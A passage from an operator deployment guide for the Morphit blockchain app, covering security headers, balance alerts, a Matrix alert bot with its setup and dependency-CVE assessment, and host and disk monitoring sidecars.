- `worker-src 'self' blob:` — Web Workers from same origin
  (the service worker) plus `blob:` (the altcha
  proof-of-work worker is built from an in-memory blob);
  without `blob:`, the anti-bot challenge on registration
  fails to run
- `frame-ancestors 'none'` — this page cannot be embedded
  in another site's iframe (the header form of the
  X-Frame-Options DENY above; it only works as a header,
  which is one reason the CSP is not a meta tag)
- `base-uri 'self'` — `<base>` tag only points to same
  origin
- `form-action 'self'` — form submits only to same origin
- `object-src 'none'` — no Flash, Java, or other
  plugins
- `media-src 'none'`, `child-src 'none'`, `frame-src
  'none'` — the app embeds no audio/video, iframes, or
  nested browsing contexts, so these are locked shut as
  defense-in-depth
- `manifest-src 'self'` — the PWA web-app manifest loads
  only from the same origin

### HTTPS-only requirement

Serve the frontend over HTTPS only. HSTS will enforce
this on repeat visitors but doesn't help the first
request. A typical nginx pattern:

```nginx
server {
    listen 80;
    listen [::]:80;
    server_name morphit.example.org;
    return 301 https://$server_name$request_uri;
}
server {
    listen 443 ssl http2;
    listen [::]:443 ssl http2;
    server_name morphit.example.org;
    # ... SSL config, headers above, root path to build/ ...
}
```

### Verification

From a different machine, run:

```bash
curl -sI https://morphit.example.org/ | grep -iE "(strict-transport|x-content|referrer|x-frame|permissions-policy|content-security)"
```

Expected: all six headers present. If any are missing,
fix your web server config before making the deployment
public.

### Troubleshooting: account avatars show as broken images

If newly-generated account avatars (the heart identicons on the
onboarding "your keys are ready" screen, profile chips, the avatar
menu, etc.) render as the browser's broken-image icon, and the browser
console / **Issues** panel reports a Content-Security-Policy violation
for `data:image/svg+xml` requests, your *deployed* CSP is older than
this config. Identicons are inline `data:` SVGs generated in the
browser, so the `img-src` directive must include `data:` — this config
ships `img-src 'self' data: blob:`. (The avatars are valid `data:` URIs;
the CSP is what blocks them, so rebuilding the frontend bundle alone
does NOT fix it.)

Check two things, in order:

1. **The served header.** DevTools → Network → click the HTML document
   request → Response Headers → `content-security-policy` (or from a
   shell: `curl -sI https://your-site/ | grep -i content-security`). If
   its `img-src` is just `'self'` (no `data:`) — or there is no `img-src`
   at all, in which case images fall back to `default-src` and `data:`
   URIs are still blocked — your reverse proxy is serving an out-of-date
   policy. *Where the CSP lives depends on what terminates TLS for you:*
   on bare metal it's the `add_header Content-Security-Policy` in
   `ops/nginx/web.conf` (`nginx -t && nginx -s reload`); behind BunkerWeb
   it's the `CONTENT_SECURITY_POLICY` setting from
   `ops/bunkerweb/bunkerweb.env.example` (restart the BunkerWeb
   container). If you front the site some other way — e.g. you expose the
   BunkerWeb-compose `frontend` nginx directly with the `bunkerweb`
   service disabled, or use another proxy — the header is an `add_header
   Content-Security-Policy` line in *that* config. Find the file with
   `sudo grep -rni 'content-security-policy' <your-edge-config-dir>`
   (search the response-HEADER spelling `Content-Security-Policy`, **not**
   the `CONTENT_SECURITY_POLICY` env-var spelling — a grep for the latter
   will miss an nginx `add_header`), bring its value in line with the
   canonical one above, and reload/restart that proxy after a `nginx -t`.
2. **The service worker cache.** A previously-cached HTML response can
   keep enforcing the old CSP header even after the proxy is fixed.
   Hard-reload bypassing the cache, or DevTools → Application → Storage
   → **Clear site data** (which also unregisters the service worker),
   then reload.

The shipped policy is correct and is guarded by
`scripts/csp-header-consistency-smoke.ts` (CI fails if `img-src` ever
loses `data:`), so a broken-avatar report is always a stale-deployment
or stale-cache symptom — never a code change.

---

## 16. Operator-account balance alerts

The indexer can watch your relay and fees accounts on-chain and
alert you when either drops below a threshold. This catches
silent drain: a @morphit-relay that runs out of BLURT stops
processing welcome bonuses, dust refills, and loyalty grants
without crashing; without alerts you'd only hear about it when
users complain.

The scanner is OFF by default. To enable, set one or both
thresholds to a non-zero value. Both accounts are monitored
independently — you can alert on the relay without alerting on
fees, or vice versa.

### Configuration

Add to the indexer's systemd unit (or `.env` if that's how you
load environment variables):

> **Tip:** these two thresholds are operator-tunable via
> `morphit.config.env` (see §23) — copy
> `ops/env/morphit.config.env.example` to `morphit.config.env` and
> uncomment the relevant lines.  OS-set env vars (SystemD
> `Environment=`, Docker `-e`, shell `export`) always win
> over the file, so existing env-driven deployments keep
> working unchanged.

```ini
# Alert when @morphit-relay drops below 100 BLURT. Set to 0 to
# disable monitoring for this account.
Environment="MORPHIT_INDEXER_OPERATOR_BALANCE_RELAY_THRESHOLD_BLURT=100"

# Alert when @morphit-fees drops below 10 BLURT. Fees normally
# accumulate rather than drain, so a drop below 10 typically
# indicates either an over-aggressive auto-sweep or something
# wrong with the account. Set to 0 to disable.
Environment="MORPHIT_INDEXER_OPERATOR_BALANCE_FEES_THRESHOLD_BLURT=10"

# Optional: how often the scanner polls. Default 15 min.
# Environment="MORPHIT_INDEXER_OPERATOR_BALANCE_INTERVAL_MS=900000"

# Optional: how many consecutive RPC failures trigger a
# SUSTAINED_RPC_FAILURE alert. Default 3.
# Environment="MORPHIT_INDEXER_OPERATOR_BALANCE_FAILURE_ALERT_THRESHOLD=3"
```

Reload + restart the indexer:

```sh
sudo systemctl daemon-reload
sudo systemctl restart morphit-indexer.service
```

### Choosing thresholds

The relay threshold is the most important. Rough rule: set it
to cover at least 24-48h of normal outflow (welcome bonuses +
loyalty delegations + dust refills) so you have time to notice
and top up before the relay actually empties. For a small
instance, 50-100 BLURT is typical; a busy instance might want
500+ BLURT of runway. You know your own volume better than we
do — look at 7 days of outgoing transfers from your relay on
`blocks.blurtwallet.com` to calibrate.

The fees threshold should be near zero. Fees accumulate
naturally; the only ways the balance drops are a manual sweep,
a misconfigured automated sweep, or a compromised account.
Setting fees threshold to ~10 BLURT catches all three.

### What the alerts look like

By default, alerts go to the structured logger (module
`operator-balance`). On a systemd box that means they land in
`journalctl` as JSON:

```sh
sudo journalctl -u morphit-indexer.service | grep '\[operator-balance\]'
```

Four alert kinds:

- `LOW_BALANCE` — downward crossing. Fires once per cross; as
  long as balance stays below threshold, the scanner stays
  quiet. Payload includes current balance, threshold, account,
  and role (`relay` / `fees`).
- `RECOVERED` — upward crossing after a `LOW_BALANCE`. Lets you
  confirm your top-up landed. Fires once per recovery.
- `SUSTAINED_RPC_FAILURE` — N consecutive failures to reach
  Blurt for the balance check. Important because "can't check"
  silently prevents alerts; you want to know your alerting is
  blind.
- `SHAPE_ERROR` — balance string unparseable. Rare; usually
  indicates a Blurt chain upgrade that changed response shape.

### Verifying the scanner is running

The `/v1/health?verbose=1` endpoint (with `MORPHIT_INDEXER_VERBOSE_HEALTH=true`) exposes the scanner's live
state:

```sh
curl -s http://localhost:$INDEXER_PORT/v1/health?verbose=1 \
  | jq .diagnostics.operator_balances
```

Expected shape (two accounts monitored, relay currently fine,
fees not yet observed this cycle):

```json
[
  {
    "account": "morphit-relay",
    "role": "relay",
    "threshold_blurt": 100,
    "below_threshold": false,
    "last_observed_blurt": 245.137
  },
  {
    "account": "morphit-fees",
    "role": "fees",
    "threshold_blurt": 10,
    "below_threshold": null,
    "last_observed_blurt": null
  }
]
```

An empty array means no thresholds are configured (scanner
opted out). A `below_threshold: null` means the scanner hasn't
completed a successful observation for that account yet —
usually this resolves within one scan interval of boot.

### Routing alerts elsewhere (Discord, email, webhook)

The default sink writes structured JSON to the logger. If you
want alerts in Discord, on your phone, or in an incident-
management system, you have two options:

1. Tail the log and route externally. Simplest, no code
   changes. A small sidecar reads `journalctl` output, filters
   on `"module":"operator-balance"` JSON lines, and forwards
   whatever payload matches your target (Discord webhook,
   email relay, Matrix bot, PagerDuty API).

2. Replace the AlertSink at indexer build time. The scanner
   accepts an injected sink; operators with TypeScript
   comfort can fork the indexer, swap the default sink for one
   that POSTs to a webhook, and deploy. Lower latency, but
   requires maintaining a fork.

Option 1 is what most instances should pick.

### Canonical Matrix routing — apps/matrix-bot

For operators picking Matrix as their alert channel, the morphit
repo ships a turnkey sidecar at `apps/matrix-bot/` that implements
Option 1 above with a tier-aware classifier.  Same shipping pattern
as `ops/bunkerweb/`, `ops/nginx/`, `ops/systemd/`, etc. — copy + edit
the env file, then activate with `morphit-ops matrix set <mxid>`.

**Lifecycle (`morphit-ops matrix`) — installed by default, runs only when configured:**

The matrix-bot is installed by default but stays cleanly inert until you
give it an alert username, so there is nothing to run (or watch) on an
instance that doesn't use Matrix.  Manage it with one command instead of
a raw `systemctl`:

> **Set up at install time, too.** The guided install wizard (§7 of
> `RUN-A-MORPHIT-NODE.md`) offers alerts right after the Matrix-contact
> step: paste the bot account's access token + a personal `@user:server`
> recipient, and the installer sets `enable_matrix_bot: true`, writes
> `/etc/morphit/matrix-bot.env`, and turns on the host / SMART / apt /
> systemd monitors (plus certbot-expiry on a clearnet node) — i.e. a valid
> entry means alerting is ON by default. Skipping it at install is
> identical to a fresh instance: use `morphit-ops matrix` below to enable
> it later.

- `morphit-ops matrix set @you:matrix.org` — writes the alert MXID to
  `/etc/morphit/matrix-bot.env` **and** enables + (re)starts the bot. The
  MXID must be a personal `@user:server` — a `#room:server` alias is
  rejected outright (routing private alerts to a public room would leak
  security telemetry). Comma-separated multiple recipients are allowed
  (vacation coverage). The bot also needs `MORPHIT_MATRIX_BOT_ACCESS_TOKEN`
  in that file; if it's missing, the username is saved but the bot stays
  stopped with a hint, rather than starting and crash-looping on the
  missing token.
- `morphit-ops matrix clear` — empties the MXID and stops + disables the bot.
- `morphit-ops matrix test` — asks the running bot to DM you a clearly
  labelled one-off test alert, so you can confirm delivery actually works
  in a single command (no journal/classifier dance). It refuses with an
  actionable hint if no username/token is set or the bot isn't running,
  and it triggers the bot's OWN client over loopback rather than opening a
  second Matrix client — the test DM goes through the same client and
  path as a genuine alert. See "Verifying end-to-end delivery" below.
- `sudo morphit-ops matrix` (or the menu → **Matrix alerts: set up,
  change, test or turn off**) — shows the alert address and the
  service state. With nothing set up yet, it offers the guided setup
  (`sudo morphit-ops matrix setup`). Set up but stopped, it offers to
  start the bot; crashing, it shows the bot's last log lines and offers
  a restart. Set up and running, it offers **Change the alert
  address**, **Send a test alert**, **Turn Matrix alerts off** and
  **Done**.

`morphit-ops upgrade` re-checks the alert username on every upgrade and
brings the service into line automatically (enable + restart when set,
disable + stop when cleared) — so a node that gained or lost its Matrix
username between upgrades lands in the right state with no manual step.
The single source of truth is `/etc/morphit/matrix-bot.env`: the bot reads
its config there via the systemd `EnvironmentFile=` and does NOT read
`morphit.config.env`. (Fresh Ansible nodes get the service user, state
dir, unit, and env file laid down by the `matrix_bot` role; the manual
install steps below do the same by hand.)

**What it does:**

The bot tails `journalctl -u morphit-indexer -u morphit-relay -o
json --follow`, parses each line, classifies the alert into one of
three tiers (CRITICAL, WARN, INFO), and DMs the operator's MXID
in a private Matrix chat.  **The DMs are not end-to-end encrypted
by default**: they travel over TLS to the homeserver, and the
homeserver's operator can read them. Set `MORPHIT_MATRIX_ENCRYPT=1`
in `/etc/morphit/matrix-bot.env` for end-to-end encryption, and
verify the bot's device from your Matrix client first, or the
alerts arrive as "Unable to decrypt message". Three tiers,
deliberately tuned to prevent alert fatigue without losing
urgency (the full table is `TIER_RULES` in
`apps/matrix-bot/src/classifier.ts`):

- **CRITICAL** — delivered immediately, NO rate limit, NO
  aggregation.  Operator account at 0 BLURT, relay too low on
  BLURT to pay for signups (`relay-acts:relay_low_balance_for_signups`),
  chain fee spike refused (`relay-create:relay_fee_spike_refused`),
  sustained RPC failure (the alerting itself is blind), a chain
  answer that cannot be parsed (`witness-fee:shape_error`,
  `operator-balance:shape_error`), RPC operators serving different
  content for the same block
  (`btc-fee-block-confirm:fee_relevant_block_forged`,
  `poller:chain_consistency_disagreement`), daily signup ceiling
  hit, kill-switch on, and the host sidecars' critical events — a
  failed systemd unit (the backup unit included) arrives as
  `systemd:unit_failed`.
- **WARN** — rate-limited to one per category per hour, DM'd
  individually.  Low balance above zero, witness fee changed
  (`witness-fee:fee_changed`), every price upstream failed with no
  cached price (`price:all_upstreams_failed_no_cache_serving_floor`),
  a failed fee re-check pass, a fee-relevant block not confirmed by
  two RPC operators, a federation probe that threw, sequential-name
  signups refused (`relay-create:sequential_pattern_rejected`), a
  relay payment whose outcome is unknown
  (`relay-create:create_outcome_unknown`,
  `relay-drainer:row_escalated_outcome_unknown`), a new release
  available, and the host sidecars' warnings.
- **INFO** — everything without a row in that table, aggregated
  into a single daily digest sent at 09:00 UTC. Skipped entirely on
  quiet days.

The bot's loopback health check answers `503
{"ok":false,"tailer_alive":false}` while its `journalctl` reader is
not running; the bot restarts the reader with a back-off and resumes
at the last journal position it saw.

**Two distinct Matrix addresses kept separate by design:**

- `MORPHIT_MATRIX_BOT_ALERT_MXID` — **PRIVATE** MXID for alert
  DMs (`@user:server`).  Bot-only; never exposed via
  `/v1/instance` or any other public API.  Comma-separate
  multiple MXIDs for vacation coverage — the bot DMs each
  recipient on every alert.
- `MORPHIT_INDEXER_OPERATOR_MATRIX_ROOM` — **PUBLIC** room alias
  for user→operator contact (`#room:server`).  Exposed via
  `/v1/instance.operator_matrix_room`; rendered on /support,
  /about-this-instance, and the site footer as a matrix.to link.

These NEVER cross-pollinate.  A security alert routed to a public
room would be a privacy violation; an operator MXID exposed via
public API would leak the operator's private Matrix identity to
every API consumer.  The codebase enforces this at multiple
layers: branded TypeScript types (`MatrixMxid` vs
`MatrixRoomAlias`) make compile-time confusion impossible without
an explicit cast; the bot's config refuses to start if
`MORPHIT_MATRIX_BOT_ALERT_MXID` carries a `#`-prefixed value; the
indexer's config refuses to start if
`MORPHIT_INDEXER_OPERATOR_MATRIX_ROOM` carries an `@`-prefixed
value; and adversarial smoke tests (`apps/matrix-bot/scripts/
surface-invariant-smoke.ts`) independently verify every boundary
on every CI run.

**Setup:**

```sh
# 1. Create a dedicated Matrix account for the bot (NOT your
#    personal account — the bot stores a long-lived access token).
#    Most Matrix clients support "Settings → Help & About →
#    Access Token" or equivalent.

# 2. Create the system user.
sudo useradd --system --no-create-home --shell /usr/sbin/nologin \
             --groups systemd-journal morphit-matrix-bot
sudo mkdir -p /var/lib/morphit-matrix-bot
sudo chown morphit-matrix-bot:morphit-matrix-bot \
           /var/lib/morphit-matrix-bot
sudo chmod 0750 /var/lib/morphit-matrix-bot

# 3. Write /etc/morphit/matrix-bot.env (0600, root:morphit-matrix-bot):
sudo install -m 0640 -o root -g morphit-matrix-bot /dev/stdin \
     /etc/morphit/matrix-bot.env <<'ENV'
MORPHIT_MATRIX_BOT_HOMESERVER=https://matrix.org
MORPHIT_MATRIX_BOT_ACCESS_TOKEN=<bot-account-access-token>
# Leave MORPHIT_MATRIX_BOT_ALERT_MXID empty here — set it in step 6 with
# `morphit-ops matrix set`, which writes it AND enables + starts the bot.
MORPHIT_MATRIX_BOT_ALERT_MXID=
# Optional:
# MORPHIT_MATRIX_BOT_JOURNALCTL_UNITS=morphit-indexer.service,morphit-relay.service
# MORPHIT_MATRIX_BOT_DIGEST_SEND_TIME_UTC=09:00
# MORPHIT_MATRIX_BOT_DRY_RUN=false
ENV

# 4. Install matrix-bot dependencies.
#
# matrix-bot needs two NATIVE add-ons: better-sqlite3 (its state) and
# @matrix-org/matrix-sdk-crypto-nodejs (only used with
# MORPHIT_MATRIX_ENCRYPT=1).  Installs never run dependency install
# scripts (they run as root).  better-sqlite3 carries its prebuilt in its
# npm package; the crypto add-on is downloaded separately.  Both are
# checked against pinned SHA-256 values: the guided install and the
# `matrix_bot` Ansible role (roles/morphit/tasks/clone_and_build.yml,
# "Fetch and check the Matrix bot's two native binaries") do this when
# enable_matrix_bot is on.  Prefer that path; by hand:
cd /opt/morphit
sudo npm ci --ignore-scripts --workspaces --include-workspace-root \
            --no-audit --no-fund
sudo node scripts/fetch-matrix-bot-natives.mjs /opt/morphit
#   A tor-only box cannot download the crypto add-on (GitHub is
#   clearnet): use the offline bundle.

# 5. Install the systemd unit (do NOT `enable --now` it by hand — step 6
#    does that as part of setting your alert username, so the service
#    state always tracks whether a username is configured).
sudo cp /opt/morphit/ops/systemd/morphit-matrix-bot.service \
        /etc/systemd/system/
sudo systemctl daemon-reload

# 6. Set your alert username — writes MORPHIT_MATRIX_BOT_ALERT_MXID into
#    the env file AND enables + starts the bot.  Personal @user:server
#    MXID only (a #room alias is refused — it would leak private alerts).
sudo morphit-ops matrix set @you:matrix.org
#    Later:  sudo morphit-ops matrix clear   empties it + stops/disables the bot
#            sudo morphit-ops matrix         shows username, readiness, state

# 7. Verify.
sudo systemctl status morphit-matrix-bot
sudo journalctl -u morphit-matrix-bot --since '5 minutes ago'
# Expect: "morphit-matrix-bot starting." in the logs (recipients=N).
```

**Vacation coverage:** put a comma-separated list of MXIDs in
`MORPHIT_MATRIX_BOT_ALERT_MXID`.  The bot DMs every recipient on
every alert.  Your backup operator gets the same CRITICALs you do
without any extra plumbing.

**Testing the wiring:** set `MORPHIT_MATRIX_BOT_DRY_RUN=true`,
restart the unit, and the bot logs what it WOULD have sent
without actually posting to Matrix.  Useful for verifying the
classifier sees your indexer/relay log lines correctly before
going live.

**Verifying end-to-end delivery (one-time check).** The quickest check is
**`morphit-ops matrix test`** — it asks the running bot to DM you a clearly
labelled test alert through its real client (token + DM creation + delivery)
and prints exactly what happened, so most operators need nothing more. The
manual runbook below *additionally* exercises the **journal → classifier**
half of the path — worth doing if you've customized the watch-list or suspect
a `_SYSTEMD_UNIT` tagging problem. DRY_RUN above proves the classifier sees
lines; both of the checks here prove a real DM actually reaches you.  The bot
only acts on journal entries carrying `_SYSTEMD_UNIT=<watched-unit>`, and
`emit()` (ops/scripts/lib/emit.sh) guarantees that by writing through each
sidecar service's own `StandardOutput=journal` stream — so this test fires a
throwaway service that emits one CRITICAL through that exact path:

```bash
# a) Temporarily have the bot ALSO watch a throwaway unit, then restart.
#    (MORPHIT_MATRIX_BOT_JOURNALCTL_UNITS *replaces* the default list, so
#    list the defaults you rely on plus morphit-alerttest.service.)
sudo sed -i '/^MORPHIT_MATRIX_BOT_JOURNALCTL_UNITS=/d' /etc/morphit/matrix-bot.env
echo 'MORPHIT_MATRIX_BOT_JOURNALCTL_UNITS=morphit-indexer.service,morphit-relay.service,morphit-host-monitor.service,morphit-smartctl-monitor.service,morphit-fail2ban-monitor.service,morphit-mdadm-monitor.service,morphit-dmesg-monitor.service,morphit-trivy-monitor.service,morphit-postfix-monitor.service,morphit-certbot-monitor.service,morphit-apt-monitor.service,morphit-compose-monitor.service,morphit-systemd-monitor.service,morphit-journald-monitor.service,morphit-alerttest.service' | sudo tee -a /etc/morphit/matrix-bot.env >/dev/null
sudo systemctl restart morphit-matrix-bot

# b) A throwaway emit script + oneshot service (a script file avoids unit-file
#    quoting pitfalls and exercises the real emit.sh path):
sudo tee /usr/local/bin/morphit-alerttest.sh >/dev/null <<'SCRIPT'
#!/bin/bash
. /opt/morphit/ops/scripts/lib/emit.sh
export MORPHIT_EMIT_MODULE=systemd MORPHIT_EMIT_TAG=morphit-alerttest
emit info unit_failed '{"unit":"morphit-alerttest (delivery test)","sub_state":"test"}'
SCRIPT
sudo chmod +x /usr/local/bin/morphit-alerttest.sh
sudo tee /etc/systemd/system/morphit-alerttest.service >/dev/null <<'UNIT'
[Unit]
Description=Morphit matrix-bot delivery test
[Service]
Type=oneshot
ExecStart=/usr/local/bin/morphit-alerttest.sh
UNIT
sudo systemctl daemon-reload
sudo systemctl start morphit-alerttest.service
# -> a CRITICAL DM should arrive within seconds.  The FIRST message from the
#    bot account lands as a message request / invite — accept it in your client.

# c) Tear down the test (remove the unit + script + the temporary watch line):
sudo rm -f /etc/systemd/system/morphit-alerttest.service /usr/local/bin/morphit-alerttest.sh
sudo sed -i '/^MORPHIT_MATRIX_BOT_JOURNALCTL_UNITS=.*morphit-alerttest/d' /etc/morphit/matrix-bot.env
sudo systemctl daemon-reload
sudo systemctl restart morphit-matrix-bot
```

If no DM arrives, check `journalctl -u morphit-matrix-bot` for a
`failed to deliver` line (a Matrix/token error, shown verbatim); a
silent bot log plus a delivered DM is the success case (the bot only
logs delivery *failures*).  Tip: **`morphit-ops matrix test`** (above) is
the one-command version of the Matrix-delivery half of this check — it
triggers the bot's own client over its loopback healthcheck endpoint, so the
DM it sends is identical to a real alert.

**Why stdout, not `systemd-cat`:** `emit()` writes to the service's own
journal stream rather than piping to `systemd-cat`, because on some
systemd/journald builds `systemd-cat`'s entries arrive with no
`_SYSTEMD_UNIT` (the stream is opened by a short-lived helper process
whose cgroup journald can't resolve) — which would make the bot's
`-u` filter silently skip every shell-sidecar alert.  Routing through
the service stream guarantees the unit tag.  (`emit()` still falls back
to `systemd-cat` when run outside a journal-connected service.)

**For operators who prefer email/Discord/PagerDuty instead:** the
generic Option 1 advice above still applies.  matrix-bot is the
canonical sidecar but not the only one supported.

#### matrix-bot — known dependency vulnerabilities

`npm audit` reports 2 critical and several moderate CVEs that all
trace through `matrix-bot-sdk@0.7.1`'s dependency on the
deprecated `request@2.88.2` package and its transitives
(`form-data@2.3.3`, `qs`, `tough-cookie`, `uuid`).  Upgrading the
SDK to its current latest `0.8.0` does NOT fix this — `0.8.0`
still depends on the same `request@^2.88.2`.

**Practical exposure on a Morphit instance is near-zero because:**

1. matrix-bot is **opt-in** — the systemd unit only does work if
   `MORPHIT_MATRIX_BOT_ALERT_MXID` is set.  Operators who don't
   enable Matrix alerts never load the SDK into a running
   process.  If you're picking email or another channel for
   alerts, this section doesn't apply to you.
2. matrix-bot's network direction is **outbound only**.  It POSTs
   to a homeserver URL that **the operator configured via env
   var** (`MORPHIT_MATRIX_BOT_HOMESERVER`).  It does NOT accept
   inbound user URLs to fetch.  The `request`-package SSRF CVE
   requires user-controlled URLs; matrix-bot doesn't provide any.
3. The `form-data` unsafe-random-boundary CVE requires an
   attacker-controlled multipart upload.  matrix-bot doesn't
   accept multipart uploads; it only emits JSON to the
   homeserver.
4. The `qs` DoS and `tough-cookie` prototype-pollution CVEs
   require user-supplied query strings / cookies.  matrix-bot
   doesn't parse any.

**What this means for operators:**

- If you don't enable matrix-bot, you can ignore these CVEs.
- If you DO enable matrix-bot, the practical risk is minimal so
  long as you keep `MORPHIT_MATRIX_BOT_HOMESERVER` pointed at a
  homeserver you trust (which is the design intent: it's your
  Matrix homeserver, not a user's).
- An automated CVE scanner WILL flag your install.  This is
  expected; the scanner is right about the CVE numbers but
  doesn't model matrix-bot's input surface.

**Tracked for post-launch:** in the project backlog.
Two real fix options under evaluation: swap to `matrix-js-sdk`
(official Matrix SDK with a larger surface but maintained deps),
or add `npm overrides` to force-resolve transitives (needs
testing matrix-bot's actual API surface still works with
overridden versions).  Neither is a pre-launch blocker.

### Memory caps of the services

Each internet-facing service has a memory cap (systemd `MemoryMax`), so a
burst of large requests cannot take the whole box: the indexer 1536 MiB, the
relay 512 MiB, the MCP server 256 MiB. Above its cap the kernel stops the
service and systemd starts it again. The indexer's cap is about twice the
most it was measured to use honestly (735 MiB, with the account-history
route at its own limit of two 10,000-entry pages at once). `morphit-ops
upgrade` checks that the running indexer carries its cap; if the indexer
uses more than 80% of the cap at that moment, nothing is changed and the
upgrade says so. To see it, on the server:

```sh
systemctl show -p MemoryMax morphit-indexer
cat /sys/fs/cgroup/system.slice/morphit-indexer.service/memory.max
```

To set another size on purpose: `sudo systemctl edit morphit-indexer`, add
`[Service]` and `MemoryMax=<size>`, then `sudo systemctl restart
morphit-indexer`. The upgrade keeps a size you set.

The flow catch-up (`MORPHIT_INDEXER_BACKFILL_MODE=flow`) sizes its buffer
from the indexer's own memory cap (the limit of its cgroup, not the
machine's whole memory) and pauses when the process nears that cap, so
nothing needs setting. `MORPHIT_INDEXER_BACKFILL_MAX_BUFFER_MB` remains an
optional fixed ceiling if you want the buffer smaller still. The default
catch-up (`fifo`) needs nothing.

### Host-resource monitoring sidecar — disk / memory / swap / CPU

The matrix-bot tails `morphit-indexer` + `morphit-relay` journals
by default, which surfaces application-level events.  Host-level
resource exhaustion (disk full, memory critical, swap thrashing,
CPU saturated) is monitored by a separate **bash-script sidecar**
shipped at `ops/scripts/morphit-host-monitor.sh` with an
accompanying systemd timer at `ops/systemd/morphit-host-monitor.timer`.

The sidecar:

1. Runs every 5 minutes (configurable via the `.timer` file).
2. Reads `/proc/meminfo`, `df -P`, `/proc/loadavg`, `/proc/vmstat`.
3. Compares against configurable thresholds (env-tunable).
4. Emits structured JSON to journalctl via `systemd-cat -t
   morphit-host-monitor`.
5. The bot picks these up automatically because
   `morphit-host-monitor.service` is in the default
   `MORPHIT_MATRIX_BOT_JOURNALCTL_UNITS` list.

Three tiers per resource:

| Resource | INFO threshold | WARN threshold | CRITICAL threshold |
|---|---|---|---|
| Disk usage | >70% | >85% | >95% |
| Memory usage | >70% | >85% | >95% |
| Swap usage | >25% | >50% | >75% |
| Swap thrashing (pages/sec) | — | >100 | >1000 |
| CPU saturation (load/cores) | >1.5x | >3x | >5x |

All thresholds are env-tunable.  The defaults are reasonable for
a 1-4 vCPU / 2-8 GB RAM VPS — operators on heavier hardware may
relax them; operators on tighter hardware may tighten them.

**Setup:**

```sh
# 1. Create the system user.
sudo useradd --system --no-create-home --shell /usr/sbin/nologin \
             morphit-host-monitor
sudo mkdir -p /var/lib/morphit-host-monitor
sudo chown morphit-host-monitor:morphit-host-monitor \
           /var/lib/morphit-host-monitor
sudo chmod 0750 /var/lib/morphit-host-monitor

# 2. (Optional) Write /etc/morphit/host-monitor.env with operator-
#    tuned thresholds.  See ops/scripts/morphit-host-monitor.sh
#    for the full list.  Skip if the defaults are fine.

# 3. Install + enable the timer.
sudo cp /opt/morphit/ops/systemd/morphit-host-monitor.service \
        /etc/systemd/system/
sudo cp /opt/morphit/ops/systemd/morphit-host-monitor.timer \
        /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now morphit-host-monitor.timer

# 4. Verify (the timer fires once 30s after boot, then every 5m).
sudo systemctl list-timers morphit-host-monitor.timer
sudo journalctl -u morphit-host-monitor --since '10 minutes ago'
# Expect: structured JSON lines on stdout when any threshold is
# breached.  No output means everything is within INFO thresholds.
```

**Configurable env vars** (with defaults):

```ini
# /etc/morphit/host-monitor.env
MORPHIT_HOST_DISK_CRITICAL=95
MORPHIT_HOST_DISK_WARN=85
MORPHIT_HOST_DISK_INFO=70
MORPHIT_HOST_DISK_PATHS=/          # space-separated; add /var if separate

MORPHIT_HOST_MEM_CRITICAL=95
MORPHIT_HOST_MEM_WARN=85
MORPHIT_HOST_MEM_INFO=70

MORPHIT_HOST_SWAP_CRITICAL=75
MORPHIT_HOST_SWAP_WARN=50
MORPHIT_HOST_SWAP_INFO=25

MORPHIT_HOST_SWAP_THRASH_CRITICAL=1000   # pages/sec
MORPHIT_HOST_SWAP_THRASH_WARN=100

MORPHIT_HOST_CPU_CRITICAL=5.0      # loadavg / cores ratio
MORPHIT_HOST_CPU_WARN=3.0
MORPHIT_HOST_CPU_INFO=1.5

# All-mount sweep (skip-list extended) — extends the
# operator-configured MORPHIT_HOST_DISK_PATHS check with a sweep
# of every writable mount that isn't a pseudo-filesystem.
# Catches Docker volumes, encrypted overlay mounts, runaway
# tmpfs.  Set to 0 to disable; uses the same DISK_* thresholds.
# Pseudo-fs are always skipped (proc, sysfs, cgroup, devtmpfs,
# squashfs; Docker storage drivers overlay/overlay2/aufs and
# their rootless fuse.fuse-overlayfs analog; NFS server-side
# pseudo-FS rpc_pipefs and nfsd; and network mounts
# fuse.rclone/fuse.s3fs/fuse.sshfs whose `df` percentages are
# meaningless and can stall the sweep).
MORPHIT_HOST_SCAN_MOUNTS=1
```

In addition to the operator-configured paths in `MORPHIT_HOST_DISK_PATHS`,
the all-mount sweep emits three additional event types:
`mount_critical` / `mount_warn` / `mount_info` (with the same
threshold tiering as `disk_*`).  Payload includes `path`,
`fstype`, `percent`, and `threshold`.  This catches the
filling-bind-mount and runaway-tmpfs cases the canonical
`DISK_PATHS` doesn't cover.

**Opt-in default, same as matrix-bot.** If you don't enable the
timer, the sidecar doesn't run and no host-resource alerts fire.
Operators not using Matrix at all skip both the bot and the
sidecar.

**Adding more host-watch targets later:** the bot is open to any
unit name listed in `MORPHIT_MATRIX_BOT_JOURNALCTL_UNITS`.  If
you write your own monitor (e.g. a Nagios plugin wrapper) that
emits the same `{ts, level, module, event, context}` JSON shape
via `systemd-cat -t <your-name>`, the bot will tier-route it
through the classifier.  Unknown (module, event) pairs default
to INFO (digest); add an explicit matcher in
`apps/matrix-bot/src/classifier.ts` if you want CRITICAL or WARN
routing for a specific event.

### Extended monitoring sidecars — smartctl, fail2ban, mdadm

Three additional sidecars use the same emit-via-systemd-cat
pattern as the host-resource monitor.  Each is opt-in (operator
must enable the timer) and is included in the bot's default
`MORPHIT_MATRIX_BOT_JOURNALCTL_UNITS` so alerts route
automatically once the timer is enabled.

#### Disk SMART health — `morphit-smartctl-monitor`

Polls `smartctl -H -A -l selftest` on every detected non-loop
block device every 6 hours.  Emits structured JSON via
`systemd-cat -t morphit-smartctl-monitor`.

Events emitted:

| Event | Tier | Trigger |
|---|---|---|
| `smart_failed` | CRITICAL | SMART overall-health self-assessment FAILED |
| `self_test_failed` | CRITICAL | Most recent self-test reports failure |
| `temperature_critical` | CRITICAL | Disk ≥ 60°C (env: `MORPHIT_SMART_TEMP_CRITICAL`) |
| `temperature_warn` | WARN | Disk ≥ 50°C (env: `MORPHIT_SMART_TEMP_WARN`) |
| `reallocated_sectors` | WARN | `Reallocated_Sector_Ct > 0` |
| `pending_sectors` | WARN | `Current_Pending_Sector > 0` |
| `temperature_sustained_high` | WARN | SCT thermal log: lifetime max temp ≥ `TEMP_WARN + 5°C` (drive hit WARN+ at least once even if cool right now) |
| `temperature_overlimit_count` | WARN | SCT thermal log: drive firmware's over-temperature counter is non-zero |
| `smartctl_unavailable` | INFO | smartmontools not installed |

The SCT thermal-log events (`temperature_sustained_high` and
`temperature_overlimit_count`) come from `smartctl -l scttempsts`,
which the drive itself maintains.  They surface trends the
